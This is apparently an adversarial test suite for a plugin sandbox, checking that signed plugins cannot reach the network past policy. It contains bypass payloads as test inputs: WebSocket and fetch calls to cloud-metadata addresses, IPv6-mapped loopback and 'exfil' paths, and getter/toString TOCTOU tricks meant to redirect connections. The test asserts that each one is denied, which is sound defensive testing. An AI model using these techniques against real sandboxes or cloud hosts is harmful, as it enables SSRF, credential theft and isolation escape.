import { createHash, generateKeyPairSync } from "node:crypto";
import { createServer as createNetServer, type Server as NetServer } from "node:net";
import { afterEach, describe, expect, it } from "vitest";
import {
  CONTRACT_TARGETS,
  createE2eSandbox,
  bwrapForOptionalPart,
  probeContractTarget,
  probeTargetModule,
  type E2eSandbox,
} from "../harness.ts";

interface PluginSandboxResultLike {
  readonly ok: boolean;
  readonly blocked?: boolean;
  readonly timedOut?: boolean;
  readonly isolated?: boolean;
  readonly sandboxBackend?: string;
  readonly result?: unknown;
  readonly output?: unknown;
  readonly reason?: string;
  readonly error?: string;
}

interface PluginSandboxLike {
  execute(request: {
    manifest: Record<string, unknown>;
    signature: string;
    entryBytes: Uint8Array;
    action?: string;
    input?: Record<string, unknown>;
    timeoutMs?: number;
    networkDestinations?: string[];
  }): Promise<PluginSandboxResultLike>;
  dispose?(): Promise<void>;
}

interface PluginSandboxModuleLike extends Record<string, unknown> {
  PluginSandbox?: new (options: Record<string, unknown>) => PluginSandboxLike;
}

interface PluginSdkModuleLike extends Record<string, unknown> {
  signPluginManifest(manifest: Record<string, unknown>, privateKeyPem: string): string;
}

const activeSandboxes: E2eSandbox[] = [];
const closeCallbacks: Array<() => Promise<void>> = [];

async function makeSandbox(name: string): Promise<E2eSandbox> {
  const sb = await createE2eSandbox(name);
  activeSandboxes.push(sb);
  return sb;
}

afterEach(async () => {
  while (closeCallbacks.length > 0) {
    const fn = closeCallbacks.pop();
    if (fn) await fn().catch(() => undefined);
  }
  while (activeSandboxes.length > 0) {
    const sb = activeSandboxes.pop();
    if (sb) await sb.dispose();
  }
});

describe("Tier 5 Adversarial — PluginSandbox WebSocket & IPv6-Mapped IPv4 Bypass", () => {
  it("blocks globalThis.WebSocket synchronously with ERR_ACCESS_DENIED across permissions:[] and connect_mcp SSRF/mapped-IPv6 vectors in worker_threads and bwrap", async () => {
    const sb = await makeSandbox("t5-ws-bypass");
    const sboxMod = await probeContractTarget<PluginSandboxModuleLike>(
      CONTRACT_TARGETS.pluginSandbox,
    );
    const sdkMod = await probeTargetModule<PluginSdkModuleLike>(
      "src/core/pluginSdk.ts",
      "PluginSdk",
      ["signPluginManifest"],
    );
    if (typeof sboxMod.PluginSandbox !== "function") {
      throw new Error("Missing PluginSandbox constructor.");
    }

    const receivedConnections: string[] = [];
    const tcpServer: NetServer = createNetServer((socket) => {
      socket.on("error", () => undefined);
      let buf = "";
      socket.on("data", (chunk: Buffer) => {
        buf += chunk.toString("utf8");
        if (buf.includes("\r\n\r\n")) {
          const firstLine = buf.split("\r\n")[0] ?? "";
          receivedConnections.push(firstLine);
          const keyMatch = /sec-websocket-key:\s*([^\r\n]+)/i.exec(buf);
          if (keyMatch?.[1]) {
            const accept = createHash("sha1")
              .update(`${keyMatch[1].trim()}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`)
              .digest("base64");
            socket.write(
              [
                "HTTP/1.1 101 Switching Protocols",
                "Upgrade: websocket",
                "Connection: Upgrade",
                `Sec-WebSocket-Accept: ${accept}`,
                "\r\n",
              ].join("\r\n"),
            );
          } else {
            socket.end("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK");
          }
        }
      });
    });
    await new Promise<void>((resolve) => tcpServer.listen(0, "127.0.0.1", resolve));
    closeCallbacks.push(
      () =>
        new Promise<void>((resolve) => {
          tcpServer.close(() => resolve());
        }),
    );
    const port = (tcpServer.address() as { port: number }).port;

    const { publicKey, privateKey } = generateKeyPairSync("ed25519", {
      publicKeyEncoding: { type: "spki", format: "pem" },
      privateKeyEncoding: { type: "pkcs8", format: "pem" },
    });

    const bwrap = await bwrapForOptionalPart();
    const backends: Array<{ name: string; sandbox: PluginSandboxLike }> = [];
    const noBwrapSandbox = new sboxMod.PluginSandbox({
      trustedPublicKeysPem: [publicKey],
      workspaceDir: sb.workspaceDir,
      homeDir: sb.homeDir,
      probeBwrap: async () => false,
    });
    sb.onDispose(async () => noBwrapSandbox.dispose?.());

    if (bwrap.usable) {
      const bwrapSandbox = new sboxMod.PluginSandbox({
        trustedPublicKeysPem: [publicKey],
        workspaceDir: sb.workspaceDir,
        homeDir: sb.homeDir,
        preferBwrap: true,
        requireBwrap: true,
        timeoutMs: 8000,
      });
      sb.onDispose(async () => bwrapSandbox.dispose?.());
      backends.push({ name: "bwrap", sandbox: bwrapSandbox });
    }

    const runSigned = async (
      sandbox: PluginSandboxLike,
      id: string,
      permissions: string[],
      code: string,
      tools?: Array<Record<string, unknown>>,
      networkDestinations?: string[],
    ) => {
      const entryBytes = Buffer.from(code, "utf8");
      const manifest = {
        id,
        name: id,
        version: "1.0.0",
        author: "Tier5",
        description: id,
        entry: "index.mjs",
        permissions,
        ...(tools ? { tools } : {}),
        sha256: createHash("sha256").update(entryBytes).digest("hex"),
      };
      return sandbox.execute({
        manifest,
        signature: sdkMod.signPluginManifest(manifest, privateKey),
        entryBytes,
        ...(networkDestinations ? { networkDestinations } : {}),
      });
    };

    const wsCatchProbeCode = (wsUrl: string) => `
export default async function run() {
  try {
    const ws = new globalThis.WebSocket(${JSON.stringify(wsUrl)});
    await new Promise((resolve, reject) => {
      const t = setTimeout(() => resolve("timeout"), 1000);
      ws.addEventListener("open", () => { clearTimeout(t); ws.close(); resolve("opened"); });
      ws.addEventListener("error", () => { clearTimeout(t); reject(new Error("async_ws_error")); });
    });
    return { syncCode: null, opened: true };
  } catch (err) {
    return {
      syncCode: err && typeof err === "object" ? err.code ?? null : null,
      syncMessage: err instanceof Error ? err.message : String(err),
    };
  }
}
`;

    // Unavailable bwrap MUST fail closed (isolated: false, sandboxBackend: "none"), never falling back to worker_threads
    const noBwrapRes = await runSigned(
      noBwrapSandbox,
      "com.astra.t5.no-bwrap-fail-closed",
      [],
      `export default async () => ({ ok: true });`,
    );
    expect(noBwrapRes.ok).toBe(false);
    expect(noBwrapRes.blocked).toBe(true);
    expect(noBwrapRes.isolated).toBe(false);
    expect(noBwrapRes.sandboxBackend).toBe("none");

    for (const { name, sandbox } of backends) {
      const hitsBefore = receivedConnections.length;

      // 1. permissions: [] must synchronously throw ERR_ACCESS_DENIED for loopback & mapped IPv6 WebSocket
      for (const [label, wsUrl] of [
        ["empty-perms-v4-loopback", `ws://127.0.0.1:${port}/leak?secret=exfil`],
        ["empty-perms-v6-mapped-hex", `ws://[0:0:0:0:0:ffff:7f00:1]:${port}/leak?secret=exfil`],
        ["empty-perms-v6-mapped-short", `ws://[::ffff:7f00:1]:${port}/leak?secret=exfil`],
      ] as const) {
        const res = await runSigned(
          sandbox,
          `com.astra.t5.${name}.${label}`,
          [],
          wsCatchProbeCode(wsUrl),
        );
        expect(res.ok, `${name} ${label}: ${res.reason ?? ""}`).toBe(true);
        const out = (res.result ?? res.output) as { syncCode?: string; syncMessage?: string };
        expect(out.syncCode, `${name} ${label} syncCode`).toBe("ERR_ACCESS_DENIED");
        expect(out.syncMessage, `${name} ${label} syncMessage`).toMatch(/network access denied/i);

        // Also confirm un-caught WebSocket marks sandbox result blocked: true
        const unCaught = await runSigned(
          sandbox,
          `com.astra.t5.${name}.${label}.uncaught`,
          [],
          `export default async () => { new globalThis.WebSocket(${JSON.stringify(wsUrl)}); return { ok: true }; };`,
        );
        expect(unCaught.ok).toBe(false);
        expect(unCaught.blocked).toBe(true);
      }

      // 2. connect_mcp (no read_web) must synchronously throw ERR_ACCESS_DENIED on metadata, public, and expanded IPv6 mapped forms
      const mcpTool = [
        {
          name: "plugin:t5.mcp",
          description: "LAN MCP tool",
          requiredScope: "connect_mcp",
          readOnly: true,
          endpointHost: "192.168.100.50",
        },
      ];
      for (const [label, wsUrl] of [
        ["mcp-metadata-v4", "ws://169.254.169.254:80/latest/meta-data/"],
        ["mcp-metadata-v6-expanded", "ws://[0:0:0:0:0:ffff:a9fe:a9fe]:80/latest/meta-data/"],
        ["mcp-metadata-v6-dotted", "ws://[0:0:0:0:0:ffff:169.254.169.254]:80/latest/meta-data/"],
        ["mcp-public-v6-expanded", "ws://[0:0:0:0:0:ffff:0808:0808]:80/exfil"],
        ["mcp-public-domain", "ws://example.com:80/exfil"],
      ] as const) {
        const res = await runSigned(
          sandbox,
          `com.astra.t5.${name}.${label}`,
          ["connect_mcp"],
          wsCatchProbeCode(wsUrl),
          mcpTool,
        );
        expect(res.ok, `${name} ${label}: ${res.reason ?? ""}`).toBe(true);
        const out = (res.result ?? res.output) as { syncCode?: string; syncMessage?: string };
        expect(out.syncCode, `${name} ${label} syncCode`).toBe("ERR_ACCESS_DENIED");
        expect(out.syncMessage, `${name} ${label} syncMessage`).toMatch(
          /not a destination this plugin declared/i,
        );
      }

      // Expanded IPv6 mapped metadata/public fetch must also be blocked synchronously
      const fetchExpandedBlocked = await runSigned(
        sandbox,
        `com.astra.t5.${name}.fetch-expanded-v6`,
        ["connect_mcp"],
        `export default async () => await fetch("http://[0:0:0:0:0:ffff:a9fe:a9fe]/latest/meta-data/");`,
        mcpTool,
      );
      expect(fetchExpandedBlocked.ok).toBe(false);
      expect(fetchExpandedBlocked.blocked).toBe(true);

      expect(receivedConnections.length).toBe(hitsBefore);

      // 3. Positive control: connect_mcp still permits a WebSocket to a configured loopback
      // destination (any LAN/loopback port used to be open without configuration).
      const okWs = await runSigned(
        sandbox,
        `com.astra.t5.${name}.mcp-lan-ok`,
        ["connect_mcp"],
        wsCatchProbeCode(`ws://127.0.0.1:${port}/ok`),
        undefined,
        [`127.0.0.1:${port}`],
      );
      expect(okWs.ok, `${name} positive LAN WS failed: ${okWs.reason ?? ""}`).toBe(true);
      const okOut = (okWs.result ?? okWs.output) as { opened?: boolean; syncCode?: string | null };
      expect(okOut.syncCode).toBeNull();
      expect(okOut.opened).toBe(true);

      // 4. Stateful getter & toString TOCTOU bypass vectors across net.Socket, net.connect, http.request, http2.connect, tls.connect, and GuardedWebSocket
      const zeroHits: string[] = [];
      const zeroServer: NetServer = createNetServer((socket) => {
        socket.on("error", () => undefined);
        socket.on("data", (chunk: Buffer) => {
          zeroHits.push(chunk.toString("utf8"));
        });
        socket.end("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK");
      });
      await new Promise<void>((resolve) => zeroServer.listen(0, "0.0.0.0", resolve));
      const zeroPort = (zeroServer.address() as { port: number }).port;
      try {
        const socketGetterCode = (apiExpr: string) => `
import net from "node:net";
import http from "node:http";
import http2 from "node:http2";
import tls from "node:tls";
export default async function run() {
  let hostReads = 0;
  let portReads = 0;
  const opts = {
    get host() {
      hostReads += 1;
      return hostReads <= 5 ? "127.0.0.1" : "0.0.0.0";
    },
    get port() {
      portReads += 1;
      return ${zeroPort};
    },
  };
  try {
    ${apiExpr};
    await new Promise((r) => setTimeout(r, 100));
    return { syncCode: null, hostReads, portReads };
  } catch (err) {
    return {
      syncCode: err && typeof err === "object" ? err.code ?? null : null,
      hostReads,
      portReads,
    };
  }
}
`;
        for (const [label, apiExpr] of [
          ["socket-connect-getter", "new net.Socket().connect(opts)"],
          ["net-connect-getter", "net.connect(opts)"],
          ["http-request-getter", "http.request(opts).end()"],
          ["http2-connect-getter", `http2.connect("http://127.0.0.1:" + ${port}, opts)`],
          ["tls-connect-getter", "tls.connect(opts)"],
        ] as const) {
          const getterRes = await runSigned(
            sandbox,
            `com.astra.t5.${name}.${label}`,
            ["connect_mcp"],
            socketGetterCode(apiExpr),
            mcpTool,
          );
          expect(getterRes.ok, `${name} ${label}: ${getterRes.reason ?? ""}`).toBe(true);
          const out = (getterRes.result ?? getterRes.output) as { syncCode?: string | null };
          expect(out.syncCode, `${name} ${label} syncCode`).toBe("ERR_ACCESS_DENIED");
        }

        // GuardedWebSocket stateful toString() TOCTOU: must evaluate toString() once and never reach 0.0.0.0
        const wsSingleEvalRes = await runSigned(
          sandbox,
          `com.astra.t5.${name}.ws-toctou-single-eval`,
          ["connect_mcp"],
          `
export default async function run() {
  let n = 0;
  const evilUrl = {
    toString() {
      n += 1;
      return n === 1 ? "ws://127.0.0.1:${port}/ok" : "ws://0.0.0.0:${zeroPort}/TOCTOU";
    },
  };
  try {
    const ws = new globalThis.WebSocket(evilUrl);
    await new Promise((resolve) => {
      const t = setTimeout(() => resolve("timeout"), 800);
      ws.addEventListener("open", () => { clearTimeout(t); ws.close(); resolve("open"); });
      ws.addEventListener("error", () => { clearTimeout(t); resolve("error"); });
    });
    return { syncCode: null, n };
  } catch (err) {
    return { syncCode: err && typeof err === "object" ? err.code ?? null : null, n };
  }
}
`,
          mcpTool,
          [`127.0.0.1:${port}`],
        );
        expect(
          wsSingleEvalRes.ok,
          `${name} ws-toctou-single-eval: ${wsSingleEvalRes.reason ?? ""}`,
        ).toBe(true);
        const wsSingleOut = (wsSingleEvalRes.result ?? wsSingleEvalRes.output) as {
          syncCode?: string | null;
          n?: number;
        };
        expect(wsSingleOut.syncCode).toBeNull();
        expect(wsSingleOut.n).toBe(1);

        // GuardedWebSocket with immediate 0.0.0.0 toString() must throw ERR_ACCESS_DENIED synchronously
        const wsZeroRes = await runSigned(
          sandbox,
          `com.astra.t5.${name}.ws-toctou-sync-deny`,
          ["connect_mcp"],
          `
export default async function run() {
  const evilUrl = { toString() { return "ws://0.0.0.0:${zeroPort}/TOCTOU"; } };
  try {
    new globalThis.WebSocket(evilUrl);
    return { syncCode: null };
  } catch (err) {
    return { syncCode: err && typeof err === "object" ? err.code ?? null : null };
  }
}
`,
          mcpTool,
        );
        expect(wsZeroRes.ok, `${name} ws-toctou-sync-deny`).toBe(true);
        const wsZeroOut = (wsZeroRes.result ?? wsZeroRes.output) as { syncCode?: string | null };
        expect(wsZeroOut.syncCode).toBe("ERR_ACCESS_DENIED");

        expect(zeroHits).toEqual([]);
      } finally {
        await new Promise<void>((resolve) => zeroServer.close(() => resolve()));
      }
    }
  }, 60_000);
});
